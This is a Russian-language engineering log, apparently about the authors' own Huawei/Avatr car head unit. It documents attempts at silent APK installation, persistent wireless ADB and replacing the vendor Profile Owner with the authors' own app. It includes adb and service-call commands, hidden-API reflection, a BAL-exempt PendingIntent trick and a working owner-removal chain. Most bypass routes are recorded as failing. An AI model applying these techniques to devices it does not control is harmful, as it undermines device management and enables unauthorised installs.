Использован `C:\Users\abdulaxad\Downloads\android.jar` (27 983 161 B, 22 688 классов) — **не** прошивка ALSK-G318, а generic AOSP hidden-API jar: есть `IPackageManager`, `IPackageInstaller`, `IDevicePolicyManager`, `ServiceManager`, `DevicePolicyManager.removeActiveAdmin()/clearProfileOwner()/isProfileOwnerApp()`, но **нет** `com/huawei/*`, `IPackageManager.getHwInnerService`, `SessionParams.hdbEncode`. Полезен для направлений 2/3, не для Huawei-специфичных вызовов.

### 13.1. Направление 1 — депутат car-инсталлятора: ТУПИК (живые пробы)

| Компонент | Манифест / резолвер | Проба |
|---|---|---|
| `ExtdInstPkgActivity` | `enabled="false"`, `exported="true"`, intent-filter **только** `.xapk`/`.apks` (`application/xapk-package-archive`, GLOB `.*\.xapk`) | `pm enable` → `SecurityException: Shell cannot change component state ...`; `am start` → `Error type 3 / Activity class ... does not exist`; из app uid `PendingIntent$CanceledException` |
| `ExtdInstallActivity` («тихий» подкласс: `isPureModeEnable=false`, `isShowRiskDialog=false`, `FLAG_TASK_FROM=1`) | `exported="false"` | недоступен извне |
| `ExtdPackageInstallerActivity`, `ExtdInstallReceiver` | `exported="false"` | недоступны |
| `ThirdApiActivity` | `exported="true"` | `am start` с APK-MIME стартовал без ошибки, но UI не поднял, canary не установлен; из app uid `DEPUTY launched` (PendingIntent), результата нет |
| `HiAppOpenService` | `exported="true"`, action `com.huawei.appmarket.service.intent.HIAPP_OPEN_SERVICE` | query-only + `checkSign()` whitelist |

Пакет `com.huawei.appinstaller.car` на user 11 `enabled=0`. **Ни один install-компонент недоступен стороннему приложению.**

### 13.2. Направление 2 — `PackageInstaller` + подтверждение: РАБОТАЕТ (нужен один тап)

Ключ из `marketinstaller/InstallResultReceiver.java`: `commit()` требует **`FLAG_MUTABLE`** (с `FLAG_IMMUTABLE` система не кладёт `EXTRA_STATUS`/`EXTRA_INTENT` → в Эксперименте 1 был пустой `status=-999`), а к `EXTRA_INTENT` надо добавить **`hw_adb_install=true`**, иначе X1 `InstallStart` отвергает установку.

В провайдер добавлен `confirmInstallTest` + обработка `STATUS_PENDING_USER_ACTION (-1)` в `InstallStatusReceiver`. Живой лог:
```
CONFIRMTEST createSession OK sid=845963867 pkg=uz.i_tv.player
CONFIRMTEST write OK bytes=22405427
CONFIRMTEST commit() CALLED (FLAG_MUTABLE)
INSTALL_STATUS status=-1 ...
CONFIRM launched (hw_adb_install=true)
INSTALL_STATUS status=3 pkg=uz.i_tv.player msg=INSTALL_FAILED_ABORTED: User rejected permissions
```
`UPDATE_PACKAGES_WITHOUT_USER_ACTION=true` (granted), `INSTALL_PACKAGE_UPDATES` = `signature|privileged` (не granted). `setRequireUserAction(USER_ACTION_NOT_REQUIRED)` и targetSdk 33 у canary **не** убрали `status=-1`: Huawei `computeUserActionRequirement()` всё равно форсирует действие пользователя. Диалог поднимается; программный ENTER/DPAD_CENTER его не подтвердил (активность `ServicesAndAppCenterActivity` отклоняет без реального тапа). **Итог: путь без ПК/ADB работает, но требует одного нажатия «Установить».**

### 13.3. Направление 3 — Device/Profile Owner: владелец перенесён на наше приложение

Исходно: `Profile Owner (User 11) = com.rt.marketinstaller/.AdminReceiver` (uid 1110204, provisioningState 3), `Accounts: 0`. `dpm set-device-owner` на user 11 падал «user already has a profile owner»; `set-profile-owner` — «profile owner is already set»; `remove-active-admin` — «Attempt to remove non-test admin».

**Цепочка снятия владельца (сработала без factory reset и без перезагрузки):**
1. `marketinstaller` — наш APK; `DevicePolicyManager.removeActiveAdmin()` для PO — no-op (`Device/profile owner cannot be removed`), `clearProfileOwner(ComponentName)` (hidden API) доступен самому PO → добавили `SelfRemoveReceiver`.
2. `dpm remove-active-admin` требует `testOnly` у админа, а `testOnlyAdmin` кэшируется в `device_policy.xml` (`ActiveAdmin:566/826`) и не обновляется при апдейте APK. Поэтому пересобрали `VehicleSessionInstaller` (`vehicle_test/`) с `installFlags = 2 | 4` (`INSTALL_ALLOW_TEST`), убрав синтетический `package defpackage` (иначе `app_process` → `Aborted`). DEX версии 039 заработал: `PROBE_OK`, `INSTALL_FLAGS=6`, `INSTALL_FAILED_TEST_ONLY` ушёл, `Commit: Success`.
3. `SelfRemoveReceiver`: `clearProfileOwner` → `removeActiveAdmin` → `dpm list-owners: no owners` → `pm uninstall --user 11 com.rt.marketinstaller` → **Success / GONE**.
4. `dpm set-device-owner --user 11` → `User 11 is not system user`; `dpm set-profile-owner --user 11 com.avatr.ivi.noticecenter/.AdminReceiver` → **Success**. Наше boot-приложение стало Profile Owner (`ownercheck: isProfileOwnerApp=true`).

**Ребут (adb reboot) подтверждён:** uptime 78 c, маркер `06:36:56 startProc callingUid=10126 reason=start_user_unlock`, `dpm list-owners` = `com.avatr.ivi.noticecenter/.AdminReceiver,ProfileOwner`, `SYSTEM_ALERT_WINDOW: allow` — всё пережило перезагрузку.

**Ограничение:** `isInstallerDeviceOwnerOrAffiliatedProfileOwner()` (`PackageInstallerSession:696`) = `userId == UserHandle.getUserId(installerUid) && dpmi.canSilentlyInstallPackage(...)`, но `confirmtest` после провизии и после ребута всё равно даёт `status=-1 → -3`. Одного PO на вторичном пользователе недостаточно для полностью тихой установки; вероятно, нужен Device Owner на user 0 + affiliated profile (affiliation IDs) либо обход X1 `InstallStart`. Canary `uz.i_tv.player` не установлен.

## 14. Направление B — постоянный TCP/wireless ADB (2026-12-22): ДЫРКА ЗАКРЫТА (два реальных ребута)

Цель: чтобы после каждой перезагрузки ADB по TCP поднимался сам, без ПК, и boot-автозапуск (`startProc`) мог через `AdbClient` ставить APK от uid 2000. Проверено исходниками `services.jar`, живыми командами и двумя `adb reboot`.

### 14.1. Механизм (что нашлось в прошивке)

* `IAdbManager` (`jadx_out/framework/sources/android/debug/IAdbManager.java`): `DESCRIPTOR=android.debug.IAdbManager`, `TRANSACTION_allowWirelessDebugging=4`, `TRANSACTION_getAdbWirelessPort=10`, `TRANSACTION_denyWirelessDebugging=5`, `TRANSACTION_isAdbWifiSupported=12`.
* `AdbService.initAdbState()` (:305): `mIsAdbWifiEnabled = "1".equals(SystemProperties.get("persist.adb.tls_server.enable","0"))`; observer'ы на `adb_enabled` и `adb_wifi_enabled`.
* `AdbService.systemReady()` (:537-542): **на каждом буте** пишет `adb_wifi_enabled = mIsAdbWifiEnabled ? 1 : 0` → по умолчанию `0`.
* `AdbService.AdbSettingsObserver` (:209-221): запись `1` → `setAdbEnabled(true, WIFI)`.
* `AdbService.bootCompleted()` (:408): `mDebuggingManager.setAdbEnabled(mIsAdbWifiEnabled,(byte)1)` → MSG 11/12. MSG 11 (`AdbDebuggingManager:660-682`) при отсутствии WiFi сам пишет `adb_wifi_enabled=0` (:666), при недоверенной сети — `0` (:670), при доверенной — `SystemProperties.set("persist.adb.tls_server.enable","1")` (:677) + TLS-листенер. MSG 12 (:683) сбрасывает `mAdbWifiEnabled=false`.
* `AdbService.allowWirelessDebugging()` (:392-397) требует `android.permission.MANAGE_DEBUGGING`.
* MSG 18 `AdbDebuggingManager` (:738-760) = `allowWirelessDebugging(true,bssid)`: `addTrustedNetwork(bssid)` (:744), при `str7.equals(getCurrentWifiApInfo().getBSSID())` (:747) → `Settings.Global.putInt(adb_wifi_enabled,1)` (:751) + `SystemProperties.set(persist.adb.tls_server.enable,"1")` (:755) + старт poller/потока. `getCurrentWifiApInfo()` (:352-384) берёт `WifiInfo.getBSSID()`, т.е. сравнение строгое по строке.
* `DPMS.setGlobalSetting()` (:12104-12128): `checkCallAuthorization(isDeviceOwner(getCallerIdentity(componentName)))` — **только Device Owner**; `adb_wifi_enabled` при этом **есть** в `GLOBAL_SETTINGS_ALLOWLIST` (:1355). Profile Owner не проходит.
* `/system/etc/selinux/plat_property_contexts`: `persist.adb.tls_server.enable → u:object_r:system_adbd_prop:s0`, `persist.adb.wifi. → u:object_r:adbd_prop:s0`, `service.adb.tcp.port → u:object_r:adbd_config_prop:s0 exact int`. `adbd` содержит строки `persist.adb.tcp.port`, `persist.adb.tls_server.enable`, `service.adb.tcp.port`.

### 14.2. Что работает (с ПК / из shell uid 2000)

```
adb shell "service call adb 4 i32 1 s16 'a8:29:48:55:4e:9a'"   # Result: Parcel(00000000 '....') = writeNoException
adb shell settings get global adb_wifi_enabled                  # 1
adb shell "service call adb 10"                                  # 0xb21b / 0x880d / 0x8529 — случайный TLS-порт
adb tcpip 5555                                                  # с хоста: service.adb.tcp.port=5555 (обычный TCP ADB)
```

BSSID восстановлён из `ip neigh show dev wlan0` (gateway `a8:29:48:55:4e:98`, 5 ГГц BSSID `a8:29:48:55:4e:9a`); `dumpsys wifi` его маскирует как `a8:29:**:**:4e:9a`, `cmd wifi list-scan-results` — тоже. `dumpsys adb` подтверждает `bssid=a8:29:48:55:4e:9a` в keystore, и **keystore переживает ребут**. `service call adb 12` → `1` (`isAdbWifiSupported=true`). Сами `service call`/`settings put` работают из `u:r:shell:s0` (uid 2000).

### 14.3. Boot-приложение НЕ может поднять ADB: 6 маршрутов, живой маркер

`adbWifiOn()` вызывается из `launchAll()` на каждом `startProc`. Маркер после ребута (`callingUid=10126 reason=start_user_unlock`, uid приложения на user 11 = `1110205`):

| # | Маршрут | Результат |
|---|---|---|
| R1 | `DevicePolicyManager.setGlobalSetting(admin,"adb_wifi_enabled","1")` | `SecurityException: Calling identity is not authorized` (DO-only) |
| R2 | `Settings.Global.putString(...)` | `SecurityException: Permission denial: writing to settings requires:android.permission.WRITE_SECURE_SETTINGS` |
| R3 | `/system/bin/settings put global ...` (exec от app uid) | `Permission Denial: getCurrentUser() ... requires android.permission.INTERACT_ACROSS_USERS` |
| R4 | `ServiceManager.getService("adb")` + `transact(4)` | `IllegalStateException: service 'adb' is null` (servicemanager скрывает сервис от untrusted app) |
| R5 | `/system/bin/service call adb 4 ...` | `service: Service adb does not exist` |
| R6 | `SystemProperties.set("persist.adb.tls_server.enable","1")` | `RuntimeException: failed to set system property` |
| — | `cmd appops set ... WRITE_SECURE_SETTINGS allow` | `Error: Unknown operation string: WRITE_SECURE_SETTINGS` (это permission, не appop) |

Итог: у app uid нет `MANAGE_DEBUGGING`, `WRITE_SECURE_SETTINGS`, доступа к binder-сервису `adb` и права писать `system_adbd_prop`. Привилегии caller'а `com.huawei.cardispctrlsvc` (`u0_a126` / `u:r:system_app:s0`) провайдеру **не передаются** — исходящие binder-вызовы идут от uid 1110205.

### 14.4. Два реальных ребута — persistence отрицательная

* **Ребут 1** (после `service call adb 4`): uptime `61.99`, `setting=0`, `service call adb 10` = `-1` (`0xffffffff`), `service.adb.tcp.port` пуст, PO на user 11 сохранился. Нюанс: перед этим ребутом `mAdbWifiEnabled` уже был `true`, поэтому MSG 18 вышел по `return` (:739) и до записи `:755` не дошёл; ребут сбрасывает флаг через `bootCompleted()` → MSG 12.
* **Ребут 2** (армирование из свежего после-ребутного состояния, `mAdbWifiEnabled=false`): до `setting=0`, после `service call adb 4` → `setting=1`, порт `0x8529`; в logcat `adbd: persist.adb.tls_server.enable changed to 1`, `Waiting for persist.adb.tls_server.enable=0` — запись свойства системой **прошла**. Затем `adb reboot` **без каких-либо команд**: uptime `89.41`, **`setting=0`**, **`port=-1`**, `tcp.port` пуст. USB ADB при этом работал сразу (`transport_id:10`).
* Причина: `systemReady()` = boot phase 550, а WiFi поднимается позже (`isFirstConnectionAfterBoot=true`, ~06:36:48). `bootCompleted()` → MSG 11 при `getCurrentWifiApInfo()==null` сам пишет `adb_wifi_enabled=0` (:666); доверенная сеть в keystore есть, но повторного MSG 11 после подключения WiFi нет. `getprop persist.adb.tls_server.enable` из shell «пусто» из-за `Access denied finding property "persist.adb.tls_server.enable"` (SELinux на чтение `system_adbd_prop`), поэтому `getprop` здесь не показатель.

### 14.5. Дополнительная проверка: `persist.adb.tcp.port`

В `adbd` есть строка `persist.adb.tcp.port` (persistent-свойство, в отличие от `service.adb.tcp.port`). Если бы его можно было записать, `adbd` поднимал бы обычный TCP ADB на 5555 после любого ребута без ПК. Живая проверка:

```
adb shell "setprop persist.adb.tcp.port 5555"   → Failed to set property 'persist.adb.tcp.port' to '5555'. See dmesg for error reason.
adb shell "setprop service.adb.tcp.port 5555"    → Failed to set property 'service.adb.tcp.port' to '5555'. See dmesg for error reason.
adb shell "getprop persist.adb.tcp.port"          → (пусто)
```
`ss -lntp | grep 5555` — пусто. Оба свойства относятся к `adbd_prop` / `adbd_config_prop` и shell'у (`u:r:shell:s0`) недоступны. Хостовый `adb tcpip 5555` пишет `service.adb.tcp.port` от лица `adbd` и работает ровно до перезагрузки.

### 14.6. Вывод

**Постоянного PC-free TCP/wireless ADB на этом билде нет.** USB ADB (`persist.sys.usb.config=manufacture,adb`) поднимается сам; TCP `adb tcpip 5555` и wireless `service call adb 4` живут только до перезагрузки и требуют ПК для повторного включения. Boot-автозапуск работает и после ребута (маркер `07:03:02 startProc callingUid=10126 reason=start_user_unlock`, `STRATEGY2 PendingIntent SENT`), но прав у него хватает только на логирование.

Цепочка «boot → wireless ADB → `AdbClient` → `pm install` от shell uid» не собирается. Остаётся направление A: обход X1 `InstallStart` / `computeUserActionRequirement()` (или реальный тап по диалогу из privileged context), либо повторное включение ADB с ПК после каждого ребута.

### 14.7. Артефакты

`NoticecenterProvider.java` (`adbWifiOn` R1–R6, `adbLog`, `runAdbWifiCmd`, `tailMarker` в `call()` — маркер теперь возвращается в Bundle, т.к. `/data/user/*/.../files/startproc_hit.txt` для shell `Permission denied`), `installer/install.bat`, `vehicle_test/`, `reboot_check.txt`, `dumpsys adb` / `dumpsys wifi` / `plat_property_contexts`, `jadx_out/services/sources/com/android/server/adb/{AdbService,AdbDebuggingManager}.java`, `jadx_out/framework/sources/android/debug/IAdbManager.java`, `jadx_out/services/sources/com/android/server/devicepolicy/DevicePolicyManagerService.java`.

## 15. Направление A — обход X1 `InstallStart` / `computeUserActionRequirement()` (2026-12-22): ТУПИК С ТОЧНЫМИ ГЕЙТАМИ

Цель: убрать `STATUS_PENDING_USER_ACTION (-1)` и получить **полностью тихую** установку APK из app uid (uid 1110205 на user 11), без тапа и без ПК. Проверено по полной smali-дисборке `device_pull/smali_c2/` + `device_pull/smali_pkginst/`, которые jadx не смог декомпилировать.

### 15.1. Источники (jadx давал «Method not decompiled»)

* `device_pull/smali_c2/com/android/server/pm/PackageInstallerSession.smali` — полные тела `computeUserActionRequirement()` (:3082), `setPermissionsResult(Z)` (:23087), `prepareForVerification()` (:12717).
* `device_pull/smali_c2/com/android/server/pm/PackageInstallerService.smali` — `createSessionInternal()` (:904), `updateHwInstallFlags()` (:4108), `setPermissionsResult(IZ)` (:6446).
* `device_pull/smali_pkginst/com/android/packageinstaller/InstallStart.smali` и `device_pull/smali_pkginst/m5.smali` — X1-гейт.
* `jadx_out/services/sources/com/android/server/pm/HwAdbManager.java` и `vehicle_test/src/defpackage/VehicleSessionInstaller.java` — HDB-верификация.

### 15.2. Точная логика `computeUserActionRequirement()` (smali:3082-3565)

Константы: `USER_ACTION_NOT_NEEDED=0`, `USER_ACTION_REQUIRED=1`, `USER_ACTION_PENDING_APK_PARSING=2`.

```
1. if (mPermissionsManuallyAccepted) return 0;                      // :3094
2. forcePermissionPrompt = (installFlags & 0x400)!=0 || requireUserAction==1   // :3116-3144
   if (forcePermissionPrompt) return 1;
3. isInstallPermissionGranted        = checkUidPermission(INSTALL_PACKAGES, mInstallerUid)
   isSelfUpdatePermissionGranted     = checkUidPermission(INSTALL_SELF_UPDATES, mInstallerUid)
   isUpdatePermissionGranted         = checkUidPermission(INSTALL_PACKAGE_UPDATES, mInstallerUid)
   isUpdateWithoutUserActionGranted  = checkUidPermission(UPDATE_PACKAGES_WITHOUT_USER_ACTION, mInstallerUid)
4. targetPackageUid = getPackageUid(pkgName,0,userId);  isUpdate = (uid != -1) || isApexSession()
5. isInstallerOfRecord = isUpdate && Objects.equals(existingInstallingPackage, getInstallerPackageName())
   isSelfUpdate        = (targetPackageUid == mInstallerUid)
6. noUserActionNecessary = isPermissionGranted || (uid==0) || (uid==1000)
                           || isInstallerDeviceOwnerOrAffiliatedProfileOwner()  // :3458-3481
   if (noUserActionNecessary) return 0;                            // :3488
7. if (isInstallDisabledForPackage(...)) return 1;                  // :3502
8. if (requireUserAction==2 && isUpdateWithoutUserActionGranted
       && (isInstallerOfRecord || isSelfUpdate)) return 2;          // :3515-3531
9. return 1;
```

`prepareForVerification()` (:12819-12830): `if (v0 != 1) → сразу в установку`, `if (v0 == 1) → sendPendingUserActionIntent()`. То есть **0 и 2 = тихая установка**, 1 = диалог.

Для нашего app uid: INSTALL_PACKAGES / INSTALL_SELF_UPDATES / INSTALL_PACKAGE_UPDATES = false, uid ≠ 0/1000, DO/affiliated PO = false. Остаётся только ветка 8, требующая уже установленного пакета (`isInstallerOfRecord`) или self-update (`isSelfUpdate`). `UPDATE_PACKAGES_WITHOUT_USER_ACTION` у нас есть (`ownercheck` = true), `requireUserAction=2` выставляем — но для **нового** пакета `isUpdate=false` → ветка 8 недостижима → `return 1`.

### 15.3. X1-гейт `InstallStart` / `m5.smali`

* `m5.g()` (:271-300): `m5.d=true` (режим adb install) выставляется, если зовущий uid==1000 **или** в intent есть `hw_adb_install=true`.
* `m5.i()` (:480-626): X1-проверка — `Lu1->h(context)` AND `!m5.d` → «not allow install unknown apps in X1!» → `n(false)` → `InstallStart.b()` → `p(-115)` → `setPermissionsResult(sid,false)` → `-115 "User rejected permissions"`. С `hw_adb_install=true` этот гейт проходится (наш `InstallStatusReceiver` его и добавляет), но диалог всё равно требует тапа.
* `InstallStart.h()->j()->m5` (:1720-1847): `m5.j()` = «adb install pkg» (ставит `launchedFromUid=-1`, обходит проверку REQUEST_INSTALL_PACKAGES); `m5.c()` = «check installer not valid»; `m5.m()` = X1/watch-проверка.

### 15.4. Живые пробы (все отрицательные)

| # | Идея | Результат |
|---|---|---|
| 1 | `setPermissionsResult(sid,true)` до и после `commit()` (hidden `@SystemApi`, рефлексия) — выставляет `mPermissionsManuallyAccepted` и шлёт MSG_INSTALL(3) | `SecurityException: PackageInstaller: Neither user 1110205 nor current process has android.permission.INSTALL_PACKAGES` (`PackageInstallerService:6452`). PRE и POST одинаково. |
| 2 | Подменить `SessionParams.installerPackageName` рефлексией (публичное hidden-поле на этом билде) | `createSessionInternal` (:1221-1241) при несовпадении с реальным installer'ом вызывает `AppOpsManager.checkPackage(callingUid, requested)` → нельзя выдать себя за чужой пакет. |
| 3 | `DevicePolicyManager.setGlobalSetting` / Runtime exec / Settings.Global.putString | закрыто ещё в §14 (DO-only / WRITE_SECURE_SETTINGS). |
| 4 | Seed canary с нашим приложением как installer of record: `pm install -i` (не реализован в Huawei-парсере, «Unknown option -i»), `pm set-installer` / `PackageManager.setInstallerPackageName` из приложения | `SecurityException: Caller does not have same cert as old installer package com.huawei.appinstaller.car` (и для нового install'а — «same cert as new installer»). HDB-путь всегда пишет installer=`com.huawei.appinstaller.car`. |
| 5 | Модифицированный `VehicleSessionInstaller` (`--installer=<pkg>`, новый DEX `vehicle-seed.dex`) — посеять с `--installer=com.avatr.ivi.noticecenter` или пустым | `Failure [INSTALL_FAILED_INTERNAL_ERROR]`; logcat `HwPackageManagerServiceUtils: install failed, ... ErrNum:-110, Intaller: com.avatr.ivi.noticecenter`, `verifyApp result:-3`. Huawei-верификатор жёстко требует installer=`com.huawei.appinstaller.car` на HDB-пути. |
| 6 | `HwAdbManager.autoPermitInstall()` / secure-ключ `adb_install_need_confirm=0` | Ключ в blacklist `HwSettingsAcl`: `settings put secure` → «--user not supported for delete and put», `content insert` → `SecurityException: Package com.android.shell with uid 2000 is not allowed to write`. Кроме того, `autoPermitInstall()` влияет только на `mHwPermissionsAccepted` при `installFlags & 0x20` (INSTALL_FROM_ADB), а `createSessionInternal` (:1245-1249) у app-uid этот флаг **принудительно сбрасывает**. |
| 7 | HDB-верификация (`params.hdbEncode/hdbArgs/hdbArgIndex` — тоже публичные hidden-поля) | `HwAdbManager.sHdbKey` задаётся только `IHwPackageManager.setHdbKey()` из shell (app uid → «app or isolated process not allowed to call», Эксперимент 2). Даже при успехе она лишь пропускает CONFIRM-диалог, но не меняет `computeUserActionRequirement()` — shell-установка тихая потому, что uid 2000 имеет INSTALL_PACKAGES. |
| 8 | `setRequireUserAction(USER_ACTION_NOT_REQUIRED)` и `targetSdk 33` у canary | Не убирают `status=-1` (см. §13.2). |

`confirmtest` после всех проб по-прежнему: `status=-1` → `CONFIRM launched (hw_adb_install=true)` → `status=3 ... INSTALL_FAILED_ABORTED: User rejected permissions`. Canary `uz.i_tv.player` в итоге не установлен (посев снят).

### 15.5. Вывод

**Полностью тихая установка НОВОГО пакета из app uid на этом user-билде структурно недостижима**: единственный обход `computeUserActionRequirement()` — `mPermissionsManuallyAccepted` (ветка 1) — упирается в `android.permission.INSTALL_PACKAGES` (signature|privileged), а Device Owner на user 0 невозможен из-за «already several users». Все Huawei-специфичные поля `SessionParams` (`hdbEncode`, `hwInstallFlags`, `isHep`, `installerPackageName`, `installFlags`) либо валидируются по uid/сертификату, либо сбрасываются системой.

Единственная непротестированная до конца цепочка: **один реальный тап пользователя** по CONFIRM-диалогу (или одна HDB-установка с ПК) делает наше приложение installer of record для этого пакета → тогда последующие **UPDATE** этого пакета должны попасть в ветку 8 и пройти тихо (`return 2`). Проверить программно не удалось: BAL блокирует подъём диалога из BroadcastReceiver, а `input keyevent 66/23` с shell его не подтверждает (активность `ServicesAndAppCenterActivity`). Требуется физический тап или правка BAL-флага через привилегированный контекст.

Практический итог прежний: без ПК после ребута рабочим остаётся только путь с **одним нажатием** (§13.2) либо повторное включение ADB с ПК (§14.6).

### 15.6. Артефакты

`device_pull/smali_c2/.../PackageInstallerSession.smali`, `PackageInstallerService.smali`, `HwAdbManager.smali`, `device_pull/smali_pkginst/InstallStart.smali`, `m5.smali`, `jadx_out/services/sources/com/android/server/pm/HwAdbManager.java`, `vehicle_test/src/defpackage/VehicleSessionInstaller.java` (добавлен опциональный `--installer=`), `/data/local/tmp/vehicle-seed.dex`, `NoticecenterProvider.java` (`silenttest`, `fixinstaller`, `silent`-ветка в `InstallStatusReceiver`).

### 15.7. Финальная проверка цепочки «1 тап → installer of record → тихий update» — ТАКЖЕ ЗАКРЫТА

Попытка дать пользователю один физический тап по CONFIRM-диалогу, чтобы наше приложение стало installer of record и последующие UPDATE пошли тихо (ветка 8 §15.2). Результат: **диалог невозможно удержать на экране**.

* chain запуска: `confirmtest` → `STATUS_PENDING_USER_ACTION (-1)` → `InstallStatusReceiver` поднимает `EXTRA_INTENT` (`CONFIRM_INSTALL` + `hw_adb_install=true`).
* Проверены три способа подъёма: прямой `startActivity` из BroadcastReceiver; **BAL-exempt `PendingIntent`** (`android.pendingIntent.backgroundActivityAllowed=1`, тот же трюк, что поднимает `redteam.tube`); **`am start --user 11 -a android.content.pm.action.CONFIRM_INSTALL ... --ez hw_adb_install true`** из shell. Все три дают одинаковый исход:
  ```
  PackageInstaller: InstallStartImpl: not allow install unknown apps in X1!
  INSTALL_STATUS status=3 pkg=uz.i_tv.player msg=INSTALL_FAILED_ABORTED: User rejected permissions
  ```
  `dumpsys activity` видит `InstallStart ... state=onResume` и через ~20–70 мс `onDestroy`; `mCurrentFocus` остаётся у `CockpitHomeLauncher` / `CarModelActivity`.
* Причина — `m5.g()` (`m5.smali:258-307`): флаг «adb install» `m5.d=true` выставляется **только** при одновременном выполнении
  `sessionId != -1` **И** `launchedFromUid == 1000` (SYSTEM_UID) **И** `callingPackage == null` **И** `hw_adb_install == true`.
  Наш app uid (1110205) и shell uid (2000) не равны 1000 → `m5.d=false` → `m5.i()` (:565-571) X1-ветка → `n(false)` → `setPermissionsResult(sid,false)` (:697) → `InstallStart.b()` → `p(-115)` → `-115 "User rejected permissions"`.
* Единственный код, способный удовлетворить `m5.g()`, — `HwAdbManager.startPackageInstallerForConfirm()` (`HwAdbManager.java:197-233`), который вызывается **внутри system_server** (uid 1000) и через `startActivityAsUser(..., ADB_INSTALLER, ...)`. Для нашей сессии он приводит к `computeUserActionRequirement()==1` (см. `status=-1`), т.е. либо возвращает false, либо его результат тоже гасится X1. Вне system_server (из app uid / shell `app_process`) этот метод дал бы `launchedFromUid != 1000` — тот же отказ.
* Исправлен попутно найденный баг инструментария: `tailMarker()` читал первые 32 КБ маркер-файла, а не хвост — заменён на `RandomAccessFile.seek(length-16384)`.

**Итог цепочки:** setup требует либо выполнения кода внутри system_server (чего нет без root/прошивки), либо Device Owner / INSTALL_PACKAGES — то есть того же самого привилегированного барьера, что и в §15.5. canary остаётся неустановленным; устройство в исходном состоянии.

### 15.8. Multi-package сессия (`setMultiPackage` + `addChildSessionId`) — ЗАКРЫТА (2026-12-22)

Методы `multitest` / `multiPackageTest()`, `multiself` / `multiSelfTest()` в `NoticecenterProvider.java`.
Гипотеза: родительская сессия с `SessionParams.isMultiPackage=true` **пропускает** `computeUserActionRequirement()`
и `sendPendingUserActionIntent()`, т.к. `prepareForVerification()` (`PackageInstallerSession.smali:12745`)
начинается с `if (params.isMultiPackage) → :cond_56` (`smali:12833`). APK кладётся в дочернюю сессию,
`parent.addChildSessionId(childSid)`, коммитится только родитель.

| Проверенный факт | Где |
|---|---|
| Родитель `isMultiPackage=true` действительно пропускает и Huawei-блок (`hdbEncode` / `mHwPermissionsAccepted` / `startPackageInstallerForConfirm`), и `computeUserActionRequirement()` — сразу `:cond_56` | `PackageInstallerSession.smali:12745,12817-12833` |
| `addChildSessionId()` НЕ простой аппенд: резолвит ребёнка через `mSessionProvider.getSession()`, проверяет `canBeAddedAsChild()`, `assertPreparedAndNotSealedLocked("addChildSessionId")`, ставит `setParentSessionId()` и `mChildSessions.put()` | `smali:19860-19982`, `2668-2708` |
| `verifyNonStaged()` родителя вызывает `prepareForVerification()` на КАЖДОМ ребёнке; если результат `null` — логирует «child session … is closed for …» и НЕ добавляет его в `verifyingChildSessions` | `smali:19428,19519,19525-19560` |
| При пустом `verifyingChildSessions` конструктор `MultiPackageVerificationParams` бросает «No child sessions found!» | `PMS:22687` / `smali MultiPackageVerificationParams.smali:138-145` |

Живой logcat (`multitest` 07:32:59, 07:37:12, 07:40:45; `multiself` 07:43:06, 07:47:14):

```
handleStreamValidateAndCommit, session ready, begin to verify & install null
sendIntentSender target:...ChildStatusIntentReceiver$1, intent:hwFlg=0x10
W PackageInstallerSession: child session ... is closed for uz.i_tv.player
E PackageInstallerSession: Failed to verify session 390414985 [INSTALL_FAILED_INTERNAL_ERROR: No child sessions found!]
    at PackageManagerService$MultiPackageVerificationParams.<init>(PackageManagerService.java:22687)
    at PackageManagerService.verifyStage(PackageManagerService.java:20008)
    at PackageInstallerSession.verifyNonStaged(PackageInstallerSession.java:2575)
dispatchSessionFinished, return code: -110, msg: No child sessions found!
INSTALL_STATUS status=1 pkg=null msg=INSTALL_FAILED_INTERNAL_ERROR: No child sessions found!
```

**Уточнение к §15.7:** там предполагалось, что ребёнка закрывает `HwAdbManager.startPackageInstallerForConfirm()`.
Это неверно: логов `VERIFY, start PackageInstallerActivity success` нет; `mHwPermissionsAccepted = true`
по умолчанию для app-сессий (§12, строка 510; `PackageInstallerSession.java:877` переопределяет его
только при `installFlags & 32`, а `createSessionInternal:485` (`installFlags &= -33`) этот бит у app uid
принудительно сбрасывает). Ребёнок возвращает `null` через **`computeUserActionRequirement()==1 →
sendPendingUserActionIntent()`** (`smali:12819-12830`); статус уходит в `ChildStatusIntentReceiver`
(`hwFlg=0x10` → `0x100`), а не в X1-диалог. Ровно поэтому «No child sessions found!» — это не ошибка
порядка создания сессий (`pm install-add-session`), а отсутствие `VerificationParams` у ребёнка.
Правка порядка (`pm`-стиль: родитель первым) ничего не меняет — проверено повторными прогонами.

**Вывод:** multi-package обход закрыт. Родитель свой гейт обходит, ребёнок — нет; `addChildSessionId`
запрещает делать ребёнка тоже `isMultiPackage` («Multi-session X can't be a child», `smali:20139-20162`).
`pm list sessions` на этом билде не реализован («Error: unknown list type 'sessions'»).

### 15.9.Self-update + `targetSdk >= 29` — ПОСЛЕДНЯЯ ВЕТКА, ТАКЖЕ ЗАКРЫТА (2026-12-22)

Из `computeUserActionRequirement()` (`smali:3514-3531`) следовала реальная лазейка:

```
requireUserAction == 2 (USER_ACTION_NOT_REQUIRED)
  && UPDATE_PACKAGES_WITHOUT_USER_ACTION
  && (isInstallerOfRecord || isSelfUpdate)  →  return 2  (тихо)
```

* `USER_ACTION_NOT_REQUIRED = 2` (`javap -constants`), `dumpsys package` подтвердил
  `android.permission.UPDATE_PACKAGES_WITHOUT_USER_ACTION: granted=true`.
* `isSelfUpdate = (targetPackageUid == mInstallerUid)` (`smali:3355-3367`) — для нашего собственного пакета
  `com.avatr.ivi.noticecenter` (uid 1110205) выполняется; `isInstallerOfRecord` не нужен thanks to OR.
* Значит, ребёнок/сессия с НАШИМ пакетом и `setRequireUserAction(2)` должен вернуть `2`, а не `1`.

Но `prepareForVerification()` имеет дополнительный AOSP/Huawei-гейт (`PackageInstallerSession.java:2446-2449`):

```java
if (iComputeUserActionRequirement == 2) {
    if (apkLite.getTargetSdk() < 29) { sendPendingUserActionIntent(); return null; }
    if (params.requireUserAction == 2) z = true;
}
```

Наш harness собран с `targetSdk 22` (для hidden API / auto `SYSTEM_ALERT_WINDOW`) → поэтому `multiself`
07:43:06 с self.apk v1/targetSdk22 всё равно дал «child session … is closed for com.avatr.ivi.noticecenter».

Собран отдельный **self-update APK** (`AndroidManifest.self.xml` + `build_self.bat`, тот же `dev.keystore`):

```
aapt2 dump badging build_self\self.apk
package: name='com.avatr.ivi.noticecenter' versionCode='2' versionName='2.0'
targetSdkVersion:'29'
```

`/data/local/tmp/harmony-autostart/self.apk` (29140 bytes), метод `selfsingle` = одиночная сессия
